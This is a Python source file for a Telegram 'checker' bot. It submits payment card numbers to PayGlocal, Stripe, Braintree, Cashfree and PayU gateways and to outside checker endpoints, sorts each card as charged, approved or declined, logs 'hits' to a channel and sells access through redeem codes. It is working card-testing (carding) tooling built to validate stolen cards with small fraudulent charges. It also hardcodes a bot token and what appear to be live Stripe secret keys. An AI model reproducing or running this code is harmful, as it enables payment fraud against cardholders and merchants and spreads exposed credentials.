#!/usr/bin/env python3
"""
MEGA Bot — checkers + admin + settings + sites.
User sees only: cmd + amount (site URLs HIDDEN).
Admin sees: full site info.
Output: only CHARGED/APPROVED/DECLINED + card + order + response.
"""
import os
import sys
import json
import re
import time
import random
import string
import asyncio
import aiohttp
from datetime import datetime, timedelta

from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application, CommandHandler, MessageHandler, CallbackQueryHandler,
    ContextTypes, filters
)

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

try: import payglocal as PG
except ImportError: PG = None
try: import cashfree_forms as CFF
except ImportError: CFF = None
try: import pau as PAYU
except ImportError: PAYU = None


# ══════════════════════════════════════════════════════════════════════
# CONFIG
# ══════════════════════════════════════════════════════════════════════
BOT_TOKEN = "9280355843:AAF8NoGqYFKF28-MMNn49B47Zhg4UrIu1ls"
ADMIN_IDS = {8685134338, 8502412301, 8952038376, 7814400733}
LOG_CHANNEL_ID = -1004362701788

AUTOSTRIPE_BASE = "https://wiardsclub.onrender.com/gateway=autostripe/key=wizard"
BT_BASE = "https://paypal-1-1.onrender.com/gate=b3/cc="
SK_BASE = ("https://skbased.stormx.pw/skbased?key=Darkboy"
           "&sk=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"
           "&pk=pk_live_mml7hIGddV0ggi8yNy6WIyGT00BY9fU39e"
           "&amount=0.50&cc=")

DEFAULT_PG_NUMBER = "9242899256"
DEFAULT_PG_AMOUNT = 100.0
DEFAULT_ST_SITE = "www.crystalhills.com"
DEFAULT_CFF_SITE = "https://payments.cashfree.com/forms/payme_ranthambore"
DEFAULT_PAYU_AMOUNT = 100
DEFAULT_PAYU_CURRENCY = "PLN"

DB_FILE = "bot_db.json"
CODES_FILE = "codes.json"

# ── SITE CATALOG (admin only, full info) ──
SITE_CATALOG_ADMIN = {
    "payglocal": {"name": "PayGlocal", "cmd": "/pg", "default_site": "api.payglocal.in", "amount": "₹100"},
    "autostripe": {"name": "AutoStripe", "cmd": "/st", "default_site": DEFAULT_ST_SITE, "amount": "$0.50"},
    "cashfree": {"name": "Cashfree Forms", "cmd": "/cff", "default_site": DEFAULT_CFF_SITE, "amount": "₹1"},
    "braintree": {"name": "Braintree", "cmd": "/bt", "default_site": "paypal-1-1.onrender.com", "amount": "$0.50"},
    "stripe": {"name": "Stripe", "cmd": "/sk", "default_site": "skbased.stormx.pw", "amount": "$0.50"},
    "payu": {"name": "PayU", "cmd": "/payu", "default_site": "secure.payu.com", "amount": "1 PLN"},
}

PREMIUM_EMOJI_IDS = {
    "✅": "5123163417326126159", "❌": "5121063440311386962",
    "🔥": "5116414868357907335", "⚡": "5219943216781995020",
    "💳": "5447453226498552490", "⏳": "5303382628773161521",
    "⚠️": "5305473345838410805", "💎": "5305726937887433606",
    "🌐": "5447602197439218445", "📊": "4911241630633165627",
    "👑": "5303547611351902889",
}


def emoji(text):
    if not text:
        return text
    result = text
    for e, eid in PREMIUM_EMOJI_IDS.items():
        result = result.replace(e, f'<tg-emoji emoji-id="{eid}">{e}</tg-emoji>')
    return result


# ══════════════════════════════════════════════════════════════════════
# DB
# ══════════════════════════════════════════════════════════════════════
def _load(f, default=None):
    if not os.path.exists(f):
        return default if default is not None else {}
    try:
        with open(f, "r", encoding="utf-8") as fp:
            return json.load(fp)
    except Exception:
        return default if default is not None else {}


def _save(f, data):
    try:
        with open(f, "w", encoding="utf-8") as fp:
            json.dump(data, fp, indent=2, default=str)
    except Exception:
        pass


def load_db():
    db = _load(DB_FILE, {"users": {}, "settings": {}})
    if "users" not in db: db["users"] = {}
    if "settings" not in db: db["settings"] = {}
    return db


def save_db(db): _save(DB_FILE, db)


def get_user(uid):
    db = load_db()
    return db["users"].get(str(uid))


def save_user(uid, data):
    db = load_db()
    db["users"][str(uid)] = data
    save_db(db)


def user_cfg(uid):
    u = get_user(uid)
    if not u:
        u = {"id": uid, "plan": "free", "expiry": 0,
             "pg_number": DEFAULT_PG_NUMBER, "pg_amount": DEFAULT_PG_AMOUNT,
             "st_site": DEFAULT_ST_SITE, "cff_site": DEFAULT_CFF_SITE,
             "payu_amount": DEFAULT_PAYU_AMOUNT, "payu_currency": DEFAULT_PAYU_CURRENCY,
             "joined": time.time(), "checked": 0, "hits": 0}
        save_user(uid, u)
    defaults = {
        "pg_number": DEFAULT_PG_NUMBER, "pg_amount": DEFAULT_PG_AMOUNT,
        "st_site": DEFAULT_ST_SITE, "cff_site": DEFAULT_CFF_SITE,
        "payu_amount": DEFAULT_PAYU_AMOUNT, "payu_currency": DEFAULT_PAYU_CURRENCY,
    }
    changed = False
    for k, v in defaults.items():
        if k not in u:
            u[k] = v
            changed = True
    if changed:
        save_user(uid, u)
    return u


def is_admin(uid): return uid in ADMIN_IDS


def is_premium(uid):
    if is_admin(uid):
        return True
    u = get_user(uid)
    if not u:
        return False
    if u.get("plan", "free") != "free" and u.get("expiry", 0) > time.time():
        return True
    return False


# ══════════════════════════════════════════════════════════════════════
# CODES
# ══════════════════════════════════════════════════════════════════════
def load_codes(): return _load(CODES_FILE, {})
def save_codes(c): _save(CODES_FILE, c)


def gen_code(plan, days):
    codes = load_codes()
    code = "BOT-" + "".join(random.choices(string.ascii_uppercase + string.digits, k=10))
    while code in codes:
        code = "BOT-" + "".join(random.choices(string.ascii_uppercase + string.digits, k=10))
    codes[code] = {"plan": plan, "days": days, "used_by": None, "created": time.time()}
    save_codes(codes)
    return code


def redeem_code(uid, code):
    codes = load_codes()
    code = code.upper().strip()
    if code not in codes:
        return None, "Invalid code"
    c = codes[code]
    if c.get("used_by"):
        return None, "Code already used"
    c["used_by"] = uid
    c["used_at"] = time.time()
    save_codes(codes)
    u = user_cfg(uid)
    u["plan"] = c["plan"]
    u["expiry"] = time.time() + c["days"] * 86400
    save_user(uid, u)
    return c, None


# ══════════════════════════════════════════════════════════════════════
# HELPERS
# ══════════════════════════════════════════════════════════════════════
def esc(s):
    return str(s or "").replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")


def extract_card(text):
    m = re.search(r"(\d{15,19})\s*[|/\s:]\s*(\d{1,2})\s*[|/\s:]\s*(\d{2,4})\s*[|/\s:]\s*(\d{3,4})", text or "")
    if not m:
        return None
    return f"{m.group(1)}|{m.group(2).zfill(2)}|{m.group(3)}|{m.group(4)}"


def _extract_order_id(raw, res):
    for k in ("order_id", "orderId", "orderID", "txn_id", "txnId",
              "transaction_id", "payment_id"):
        v = res.get(k) if isinstance(res, dict) else None
        if v:
            return str(v)
    if isinstance(raw, dict):
        for k in ("order_id", "orderId", "orderID", "txn_id", "txnId",
                  "transaction_id", "payment_id", "id"):
            v = raw.get(k)
            if v:
                return str(v)
        for sub in ("pay_resp", "card_resp", "data", "response"):
            inner = raw.get(sub)
            if isinstance(inner, dict):
                for k in ("orderId", "order_id", "txnId",
                          "transactionId", "cf_payment_id", "id"):
                    v = inner.get(k)
                    if v:
                        return str(v)
    return ""


def fmt_result(r, title):
    """Simple: CHARGED/APPROVED/DECLINED + card + order + response."""
    outcome = (r.get("outcome") or r.get("status") or "error").lower()

    if outcome == "charged":
        head = "✅ <b>CHARGED</b>"
    elif outcome in ("approved", "3ds_required", "pending"):
        head = "🔥 <b>APPROVED</b>"
    elif outcome == "declined":
        head = "❌ <b>DECLINED</b>"
    else:
        head = "⚠️ <b>ERROR</b>"

    card = r.get("card", "")
    order_id = _extract_order_id(r.get("raw_response") or {}, r)
    msg = str(r.get("message") or r.get("value") or outcome.upper())[:120]
    code = str(r.get("code") or "").strip()[:30]

    lines = [head, "━━━━━━━━━━━━━━━━", f"<b>Card:</b> <code>{esc(card)}</code>"]
    if order_id:
        lines.append(f"<b>Order:</b> <code>{esc(order_id)}</code>")
    if code and code.upper() not in ("SUCCESS", "CHARGED", "APPROVED", "DECLINED"):
        lines.append(f"<b>Code:</b> <code>{esc(code)}</code>")
    lines.append(f"<b>Response:</b> {esc(msg)}")
    lines.append("━━━━━━━━━━━━━━━━")
    return emoji("\n".join(lines))


# ══════════════════════════════════════════════════════════════════════
# CHECKERS
# ══════════════════════════════════════════════════════════════════════
async def run_pg(uid, card):
    if not PG:
        return {"outcome": "error", "message": "payglocal.py missing", "card": card}
    cfg = user_cfg(uid)
    try:
        c = PG.Card.parse(card)
    except Exception as e:
        return {"outcome": "error", "message": str(e)[:100], "card": card}
    loop = asyncio.get_event_loop()
    try:
        res = await loop.run_in_executor(
            None, lambda: PG.run(c, number=cfg["pg_number"], proxy=None,
                                 amount_inr=cfg["pg_amount"]))
        if not isinstance(res, dict):
            res = {"outcome": "error", "message": "invalid response", "card": card}
        return res
    except Exception as e:
        return {"outcome": "error", "message": str(e)[:100], "card": card}


async def run_st(uid, card):
    cfg = user_cfg(uid)
    url = f"{AUTOSTRIPE_BASE}/site={cfg['st_site']}/cc={card}"
    try:
        async with aiohttp.ClientSession() as s:
            async with s.get(url, ssl=False, timeout=60) as r:
                text = await r.text()
    except Exception as e:
        return {"outcome": "error", "message": str(e)[:100], "card": card}
    try:
        data = json.loads(text)
    except Exception:
        data = {"raw": text}
    msg = str(data.get("response") or data.get("message") or data.get("error") or "")
    up = (msg + " " + text).upper()
    outcome = "declined"
    if data.get("success") or "CHARGED" in up or "THANK" in up:
        outcome = "charged"
    elif any(k in up for k in ("APPROVED", "INSUFFICIENT", "CVV", "3DS")):
        outcome = "approved"
    return {"outcome": outcome, "message": msg, "card": card, "raw_response": data}


async def run_cff(uid, card):
    if not CFF:
        return {"outcome": "error", "message": "cashfree_forms.py missing", "card": card}
    cfg = user_cfg(uid)
    loop = asyncio.get_event_loop()
    try:
        res = await loop.run_in_executor(None, lambda: CFF.check(card, site=cfg["cff_site"]))
        if not isinstance(res, dict):
            res = {"outcome": "error", "message": "invalid response", "card": card}
        if "status_text" in res and "outcome" not in res:
            st = res["status_text"].upper()
            res["outcome"] = {"CHARGED": "charged", "APPROVED": "approved",
                              "DECLINED": "declined"}.get(st, "error")
        return res
    except Exception as e:
        return {"outcome": "error", "message": str(e)[:120], "card": card}


async def run_bt(uid, card):
    url = f"{BT_BASE}{card}"
    try:
        async with aiohttp.ClientSession() as s:
            async with s.get(url, ssl=False, timeout=60) as r:
                text = await r.text()
    except Exception as e:
        return {"outcome": "error", "message": str(e)[:100], "card": card}
    try:
        data = json.loads(text)
    except Exception:
        data = {"raw": text}
    up = json.dumps(data).upper()
    outcome = "declined"
    msg = str(data.get("message") or data.get("response") or data.get("error") or "Declined")
    if "CHARGED" in up or "SUCCESS" in up or data.get("status") == "CHARGED":
        outcome = "charged"
    elif any(k in up for k in ("APPROVED", "INSUFFICIENT", "CVV", "3DS")):
        outcome = "approved"
    return {"outcome": outcome, "message": msg, "card": card, "raw_response": data}


async def run_sk(uid, card):
    url = f"{SK_BASE}{card}"
    try:
        async with aiohttp.ClientSession() as s:
            async with s.get(url, ssl=False, timeout=60) as r:
                text = await r.text()
    except Exception as e:
        return {"outcome": "error", "message": str(e)[:100], "card": card}
    try:
        data = json.loads(text)
    except Exception:
        data = {"raw": text}
    msg = str(data.get("message") or data.get("response") or data.get("error") or "")
    up = (msg + " " + text).upper()
    outcome = "declined"
    if data.get("status") == "CHARGED" or "CHARGED" in up:
        outcome = "charged"
    elif any(k in up for k in ("APPROVED", "INSUFFICIENT", "CVV", "3DS")):
        outcome = "approved"
    return {"outcome": outcome, "message": msg, "card": card, "raw_response": data}


async def run_payu(uid, card):
    if not PAYU:
        return {"outcome": "error", "message": "pau.py missing", "card": card}
    cfg = user_cfg(uid)
    loop = asyncio.get_event_loop()

    def _run():
        p = PAYU.PayUProcessor(
            amount=int(cfg.get("payu_amount", DEFAULT_PAYU_AMOUNT)),
            currency=cfg.get("payu_currency", DEFAULT_PAYU_CURRENCY)
        )
        try:
            res = p.process(card)
            if not isinstance(res, dict):
                res = {"outcome": "error", "message": "invalid response"}
            return res
        finally:
            p.cleanup()

    try:
        return await loop.run_in_executor(None, _run)
    except Exception as e:
        return {"outcome": "error", "message": str(e)[:120], "card": card}


# ══════════════════════════════════════════════════════════════════════
# LOGS
# ══════════════════════════════════════════════════════════════════════
async def send_log(ctx, text, photo=None):
    try:
        if photo:
            await ctx.bot.send_photo(LOG_CHANNEL_ID, photo=photo,
                                       caption=emoji(text), parse_mode="HTML")
        else:
            await ctx.bot.send_message(LOG_CHANNEL_ID, emoji(text), parse_mode="HTML")
    except Exception:
        pass


# ══════════════════════════════════════════════════════════════════════
# COMMANDS — USER
# ══════════════════════════════════════════════════════════════════════
async def cmd_start(update, ctx):
    u = update.effective_user
    user_cfg(u.id)
    txt = (f"👋 <b>Welcome {esc(u.first_name)}!</b>\n"
           "━━━━━━━━━━━━━━━━\n"
           "<i>/help — commands</i>\n"
           "<i>/sites — all gateways</i>\n"
           "<i>/redeem &lt;code&gt;</i>")
    await update.message.reply_text(emoji(txt), parse_mode="HTML")


async def cmd_help(update, ctx):
    txt = ("📋 <b>Commands</b>\n"
           "━━━━━━━━━━━━━━━━\n"
           "<b>💳 Checkers:</b>\n"
           "/pg — PayGlocal\n"
           "/st — AutoStripe\n"
           "/cff — Cashfree\n"
           "/bt — Braintree\n"
           "/sk — Stripe\n"
           "/payu — PayU\n"
           "━━━━━━━━━━━━━━━━\n"
           "<b>🌐 Info:</b>\n"
           "/sites — all gateways\n"
           "━━━━━━━━━━━━━━━━\n"
           "<b>👤 Account:</b>\n"
           "/profile\n"
           "/redeem <code>\n"
           "/feedback\n"
           "━━━━━━━━━━━━━━━━\n"
           "<b>⚙️ Settings:</b>\n"
           "/settings\n"
           "/pgnumber /pgamount\n"
           "/stsite /cffsite\n"
           "/payuamount /payucurrency\n"
           "━━━━━━━━━━━━━━━━\n"
           "<b>👑 Admin:</b>\n"
           "/admin")
    await update.message.reply_text(emoji(txt), parse_mode="HTML")


async def cmd_ping(update, ctx):
    await update.message.reply_text("🏓 Pong!")


async def cmd_id(update, ctx):
    await update.message.reply_text(
        f"🆔 <code>{update.effective_user.id}</code>", parse_mode="HTML")


async def cmd_sites(update, ctx):
    """User sees only: name + cmd + amount. NO site URLs."""
    lines = ["🌐 <b>Available Gateways</b>", "━━━━━━━━━━━━━━━━"]
    for key, site in SITE_CATALOG_ADMIN.items():
        lines.append(
            f"<b>{site['name']}</b>\n"
            f"├ <b>Cmd:</b> <code>{site['cmd']}</code>\n"
            f"└ <b>Amount:</b> {site['amount']}"
        )
        lines.append("━━━━━━━━━━━━━━━━")
    lines.append("<i>Settings: /settings</i>")
    await update.message.reply_text(emoji("\n".join(lines)),
                                     parse_mode="HTML",
                                     disable_web_page_preview=True)


async def cmd_gates(update, ctx):
    await cmd_sites(update, ctx)


async def cmd_profile(update, ctx):
    u = update.effective_user
    cfg = user_cfg(u.id)
    exp = cfg.get("expiry", 0)
    exp_str = datetime.fromtimestamp(exp).strftime("%Y-%m-%d") if exp else "N/A"
    txt = (f"👤 <b>Profile</b>\n"
           "━━━━━━━━━━━━━━━━\n"
           f"<b>ID:</b> <code>{u.id}</code>\n"
           f"<b>Plan:</b> {cfg.get('plan','free')}\n"
           f"<b>Expiry:</b> {exp_str}\n"
           f"<b>Checked:</b> {cfg.get('checked',0)}\n"
           f"<b>Hits:</b> {cfg.get('hits',0)}\n"
           "━━━━━━━━━━━━━━━━\n"
           "<i>Settings: /settings</i>")
    await update.message.reply_text(emoji(txt), parse_mode="HTML")


async def cmd_redeem(update, ctx):
    if not ctx.args:
        await update.message.reply_text("Usage: /redeem BOT-XXXX")
        return
    c, err = redeem_code(update.effective_user.id, ctx.args[0])
    if err:
        await update.message.reply_text(f"❌ {err}")
        return
    await update.message.reply_text(
        emoji(f"✅ <b>Redeemed!</b>\nPlan: {c['plan']}\nDays: {c['days']}"),
        parse_mode="HTML")


async def cmd_feedback(update, ctx):
    ctx.user_data["awaiting_feedback"] = True
    await update.message.reply_text("📝 Send feedback. /cancel to cancel.")


async def cmd_cancel(update, ctx):
    ctx.user_data.pop("awaiting_feedback", None)
    await update.message.reply_text("✅ Cancelled.")


async def handle_feedback(update, ctx):
    if not ctx.user_data.get("awaiting_feedback"):
        return
    ctx.user_data.pop("awaiting_feedback", None)
    u = update.effective_user
    text = update.message.text or update.message.caption or ""
    photo = update.message.photo[-1].file_id if update.message.photo else None
    log_msg = (f"📝 <b>FEEDBACK</b>\n"
               "━━━━━━━━━━━━━━━━\n"
               f"👤 <code>{u.id}</code>\n"
               f"📋 {esc(text[:500])}")
    await send_log(ctx, log_msg, photo=photo)
    await update.message.reply_text("✅ Feedback sent!")


# ══════════════════════════════════════════════════════════════════════
# SETTINGS
# ══════════════════════════════════════════════════════════════════════
async def cmd_settings(update, ctx):
    cfg = user_cfg(update.effective_user.id)
    txt = ("⚙️ <b>Your Settings</b>\n"
           "━━━━━━━━━━━━━━━━\n"
           "<b>💳 PayGlocal:</b>\n"
           f"  • number: <code>{cfg['pg_number']}</code>\n"
           f"  • amount: ₹{cfg['pg_amount']}\n"
           "━━━━━━━━━━━━━━━━\n"
           "<b>🌐 AutoStripe:</b>\n"
           "  • site: <i>set via /stsite</i>\n"
           "━━━━━━━━━━━━━━━━\n"
           "<b>💠 Cashfree:</b>\n"
           "  • site: <i>set via /cffsite</i>\n"
           "━━━━━━━━━━━━━━━━\n"
           "<b>💎 PayU:</b>\n"
           f"  • amount: {cfg['payu_amount']} {cfg['payu_currency']}\n"
           "━━━━━━━━━━━━━━━━\n"
           "<b>Change:</b> /pgnumber /pgamount /stsite /cffsite /payuamount /payucurrency")
    await update.message.reply_text(emoji(txt), parse_mode="HTML",
                                     disable_web_page_preview=True)


async def cmd_pgnumber(update, ctx):
    if not ctx.args or not ctx.args[0].isdigit() or len(ctx.args[0]) != 10:
        await update.message.reply_text("Usage: /pgnumber 9876543210")
        return
    cfg = user_cfg(update.effective_user.id)
    cfg["pg_number"] = ctx.args[0]
    save_user(update.effective_user.id, cfg)
    await update.message.reply_text(f"✅ PG number: {ctx.args[0]}")


async def cmd_pgamount(update, ctx):
    if not ctx.args:
        await update.message.reply_text("Usage: /pgamount 100")
        return
    try:
        amt = float(ctx.args[0])
        if amt < 100:
            await update.message.reply_text("⚠️ Min ₹100")
            return
        cfg = user_cfg(update.effective_user.id)
        cfg["pg_amount"] = amt
        save_user(update.effective_user.id, cfg)
        await update.message.reply_text(f"✅ PG amount: ₹{amt}")
    except ValueError:
        await update.message.reply_text("Usage: /pgamount 100")


async def cmd_stsite(update, ctx):
    if not ctx.args:
        await update.message.reply_text("Usage: /stsite www.example.com")
        return
    site = re.sub(r"^https?://", "", ctx.args[0]).rstrip("/")
    cfg = user_cfg(update.effective_user.id)
    cfg["st_site"] = site
    save_user(update.effective_user.id, cfg)
    await update.message.reply_text(f"✅ ST site: {site}")


async def cmd_cffsite(update, ctx):
    if not ctx.args:
        await update.message.reply_text("Usage: /cffsite https://payments.cashfree.com/forms/xxx")
        return
    cfg = user_cfg(update.effective_user.id)
    cfg["cff_site"] = ctx.args[0]
    save_user(update.effective_user.id, cfg)
    await update.message.reply_text("✅ CFF site set")


async def cmd_payuamount(update, ctx):
    if not ctx.args:
        await update.message.reply_text("Usage: /payuamount 100 (grosze, 100 = 1 PLN)")
        return
    try:
        amt = int(ctx.args[0])
        if amt < 100:
            await update.message.reply_text("⚠️ Min 100 (1 PLN)")
            return
        cfg = user_cfg(update.effective_user.id)
        cfg["payu_amount"] = amt
        save_user(update.effective_user.id, cfg)
        await update.message.reply_text(
            f"✅ PayU amount: {amt} grosze ({amt/100:.2f} {cfg['payu_currency']})")
    except ValueError:
        await update.message.reply_text("Usage: /payuamount 100")


async def cmd_payucurrency(update, ctx):
    if not ctx.args:
        await update.message.reply_text("Usage: /payucurrency PLN")
        return
    cur = ctx.args[0].upper()
    if cur not in ("PLN", "EUR", "USD", "GBP", "CZK"):
        await update.message.reply_text("Supported: PLN, EUR, USD, GBP, CZK")
        return
    cfg = user_cfg(update.effective_user.id)
    cfg["payu_currency"] = cur
    save_user(update.effective_user.id, cfg)
    await update.message.reply_text(f"✅ PayU currency: {cur}")


# ══════════════════════════════════════════════════════════════════════
# CHECK RUNNER
# ══════════════════════════════════════════════════════════════════════
async def _do_check(update, ctx, runner, title, cmd_name):
    uid = update.effective_user.id
    raw = " ".join(ctx.args) if ctx.args else ""
    if not raw:
        raw = (update.message.text or "").replace(f"/{cmd_name}", "", 1).strip()
    card = extract_card(raw)
    if not card:
        await update.message.reply_text(
            f"Usage: /{cmd_name} 4111111111111111|01|25|123")
        return

    status = await update.message.reply_text("⏳ Checking...")
    try:
        res = await runner(uid, card)
    except Exception as e:
        await status.edit_text(f"⚠️ {esc(str(e)[:200])}", parse_mode="HTML")
        return

    if not isinstance(res, dict):
        res = {"outcome": "error", "message": "invalid response", "card": card}

    cfg = user_cfg(uid)
    cfg["checked"] = cfg.get("checked", 0) + 1
    if res.get("outcome") in ("charged", "approved"):
        cfg["hits"] = cfg.get("hits", 0) + 1
        await send_log(ctx,
                       f"💥 <b>HIT</b> — {title}\n"
                       f"Card: <code>{res.get('card')}</code>\n"
                       f"Outcome: {res.get('outcome')}")
    save_user(uid, cfg)

    txt = fmt_result(res, title)
    try:
        await status.edit_text(txt, parse_mode="HTML", disable_web_page_preview=True)
    except Exception:
        try:
            await status.edit_text(txt[:4000], disable_web_page_preview=True)
        except Exception:
            await status.edit_text("⚠️ ERROR")


async def cmd_pg(update, ctx): await _do_check(update, ctx, run_pg, "PayGlocal", "pg")
async def cmd_st(update, ctx): await _do_check(update, ctx, run_st, "AutoStripe", "st")
async def cmd_cff(update, ctx): await _do_check(update, ctx, run_cff, "CashfreeForms", "cff")
async def cmd_bt(update, ctx): await _do_check(update, ctx, run_bt, "Braintree", "bt")
async def cmd_sk(update, ctx): await _do_check(update, ctx, run_sk, "Stripe", "sk")
async def cmd_payu(update, ctx): await _do_check(update, ctx, run_payu, "PayU", "payu")


# ══════════════════════════════════════════════════════════════════════
# ADMIN
# ══════════════════════════════════════════════════════════════════════
def admin_kb():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("📊 Stats", callback_data="adm_stats"),
         InlineKeyboardButton("👥 Users", callback_data="adm_users")],
        [InlineKeyboardButton("🎟 Gen Code", callback_data="adm_gen"),
         InlineKeyboardButton("📢 Broadcast", callback_data="adm_bc")],
        [InlineKeyboardButton("🌐 Sites", callback_data="adm_sites"),
         InlineKeyboardButton("⚙ Settings", callback_data="adm_set")],
    ])


async def cmd_admin(update, ctx):
    if not is_admin(update.effective_user.id):
        await update.message.reply_text("❌ Admin only")
        return
    await update.message.reply_text(emoji("👑 <b>Admin Panel</b>"),
                                     parse_mode="HTML", reply_markup=admin_kb())


async def admin_callback(update, ctx):
    q = update.callback_query
    uid = q.from_user.id
    if not is_admin(uid):
        await q.answer("❌ Admin only", show_alert=True)
        return
    await q.answer()
    data = q.data

    if data == "adm_stats":
        db = load_db()
        codes = load_codes()
        used = sum(1 for c in codes.values() if c.get("used_by"))
        txt = (f"📊 <b>Stats</b>\n"
               "━━━━━━━━━━━━━━━━\n"
               f"Users: <b>{len(db['users'])}</b>\n"
               f"Codes: <b>{len(codes)}</b> (used: {used})\n"
               f"Maintenance: <b>{db['settings'].get('maintenance', False)}</b>")
        await q.edit_message_text(emoji(txt), parse_mode="HTML", reply_markup=admin_kb())

    elif data == "adm_users":
        db = load_db()
        users = sorted(db["users"].values(),
                       key=lambda x: x.get("joined", 0), reverse=True)[:30]
        lines = ["👥 <b>Users</b>", "━━━━━━━━━━━━━━━━"]
        for u in users:
            lines.append(f"<code>{u['id']}</code> — {u.get('plan','free')} "
                         f"(hits: {u.get('hits',0)})")
        await q.edit_message_text(emoji("\n".join(lines)), parse_mode="HTML",
                                    reply_markup=admin_kb())

    elif data == "adm_gen":
        await q.edit_message_text("Send: <code>/gencode 7d 5</code>", parse_mode="HTML")

    elif data == "adm_bc":
        await q.edit_message_text("Send: <code>/broadcast message</code>",
                                    parse_mode="HTML")

    elif data == "adm_sites":
        # ADMIN ONLY — full site info
        lines = ["🌐 <b>Admin — All Sites</b>", "━━━━━━━━━━━━━━━━"]
        for k, s in SITE_CATALOG_ADMIN.items():
            lines.append(
                f"<b>{s['name']}</b> — <code>{s['cmd']}</code>\n"
                f"  <b>site:</b> <code>{esc(s['default_site'])}</code>\n"
                f"  <b>amount:</b> {s['amount']}")
            lines.append("━━━━━━━━━━━━━━━━")
        await q.edit_message_text(emoji("\n".join(lines)), parse_mode="HTML",
                                    reply_markup=admin_kb(),
                                    disable_web_page_preview=True)

    elif data == "adm_set":
        await q.edit_message_text(
            "Admin commands:\n"
            "• /maintenance on|off\n"
            "• /gencode <plan> <count>\n"
            "• /broadcast <msg>\n"
            "• /users\n"
            "• /ban <id> /unban <id>",
            parse_mode="HTML")


async def cmd_gencode(update, ctx):
    if not is_admin(update.effective_user.id):
        return
    if len(ctx.args) < 2:
        await update.message.reply_text("Usage: /gencode <7d|30d|unlimited> <count>")
        return
    plan = ctx.args[0].lower()
    try:
        count = int(ctx.args[1])
    except:
        await update.message.reply_text("Invalid count")
        return
    if count > 100 or count < 1:
        await update.message.reply_text("Count 1-100")
        return
    days_map = {"7d": 7, "30d": 30, "unlimited": 3650}
    if plan not in days_map:
        await update.message.reply_text("Plan: 7d/30d/unlimited")
        return
    codes = [gen_code(plan, days_map[plan]) for _ in range(count)]
    body = "\n".join(f"<code>{c}</code>" for c in codes)
    await update.message.reply_text(
        emoji(f"🎟 <b>{count} codes ({plan})</b>\n{body}"), parse_mode="HTML")


async def cmd_broadcast(update, ctx):
    if not is_admin(update.effective_user.id):
        return
    if not ctx.args:
        await update.message.reply_text("Usage: /broadcast message")
        return
    msg = " ".join(ctx.args)
    db = load_db()
    sent = 0
    for uid_str in db["users"].keys():
        try:
            await ctx.bot.send_message(int(uid_str),
                                        emoji(f"📢 <b>Broadcast</b>\n\n{msg}"),
                                        parse_mode="HTML")
            sent += 1
            await asyncio.sleep(0.05)
        except:
            pass
    await update.message.reply_text(f"✅ Sent to {sent} users")


async def cmd_users(update, ctx):
    if not is_admin(update.effective_user.id):
        return
    db = load_db()
    await update.message.reply_text(f"👥 Users: <b>{len(db['users'])}</b>",
                                     parse_mode="HTML")


async def cmd_ban(update, ctx):
    if not is_admin(update.effective_user.id) or not ctx.args:
        return
    try:
        uid = int(ctx.args[0])
        db = load_db()
        if str(uid) in db["users"]:
            db["users"][str(uid)]["plan"] = "banned"
            save_db(db)
            await update.message.reply_text(f"🚫 Banned {uid}")
    except:
        pass


async def cmd_unban(update, ctx):
    if not is_admin(update.effective_user.id) or not ctx.args:
        return
    try:
        uid = int(ctx.args[0])
        db = load_db()
        if str(uid) in db["users"]:
            db["users"][str(uid)]["plan"] = "free"
            save_db(db)
            await update.message.reply_text(f"✅ Unbanned {uid}")
    except:
        pass


async def cmd_maintenance(update, ctx):
    if not is_admin(update.effective_user.id):
        return
    db = load_db()
    curr = db["settings"].get("maintenance", False)
    new = not curr if not ctx.args else ctx.args[0].lower() in ("on", "1", "true")
    db["settings"]["maintenance"] = new
    save_db(db)
    await update.message.reply_text(f"🔧 Maintenance: {'ON' if new else 'OFF'}")


# ══════════════════════════════════════════════════════════════════════
# MAIN
# ══════════════════════════════════════════════════════════════════════
def main():
    print("[BOT] Starting...")
    print(f"  PG:    {'OK' if PG else 'MISSING (payglocal.py)'}")
    print(f"  CFF:   {'OK' if CFF else 'MISSING (cashfree_forms.py)'}")
    print(f"  PAYU:  {'OK' if PAYU else 'MISSING (pau.py)'}")

    app = Application.builder().token(BOT_TOKEN).build()

    handlers = [
        ("start", cmd_start), ("help", cmd_help),
        ("ping", cmd_ping), ("id", cmd_id),
        ("sites", cmd_sites), ("gates", cmd_gates),
        ("profile", cmd_profile), ("redeem", cmd_redeem),
        ("feedback", cmd_feedback), ("cancel", cmd_cancel),
        ("settings", cmd_settings),
        ("pgnumber", cmd_pgnumber), ("pgamount", cmd_pgamount),
        ("stsite", cmd_stsite), ("cffsite", cmd_cffsite),
        ("payuamount", cmd_payuamount), ("payucurrency", cmd_payucurrency),
        ("pg", cmd_pg), ("st", cmd_st), ("cff", cmd_cff),
        ("bt", cmd_bt), ("sk", cmd_sk), ("payu", cmd_payu),
        ("admin", cmd_admin), ("gencode", cmd_gencode),
        ("broadcast", cmd_broadcast), ("users", cmd_users),
        ("ban", cmd_ban), ("unban", cmd_unban),
        ("maintenance", cmd_maintenance),
    ]
    for name, func in handlers:
        app.add_handler(CommandHandler(name, func))

    app.add_handler(CallbackQueryHandler(admin_callback, pattern="^adm_"))
    app.add_handler(MessageHandler(filters.TEXT | filters.PHOTO, handle_feedback))

    print("[BOT] Polling...")

    async def _run():
        async with app:
            await app.start()
            await app.updater.start_polling(allowed_updates=Update.ALL_TYPES)
            await asyncio.Event().wait()

    try:
        asyncio.run(_run())
    except KeyboardInterrupt:
        print("\n[BOT] Stopped")


if __name__ == "__main__":
    main()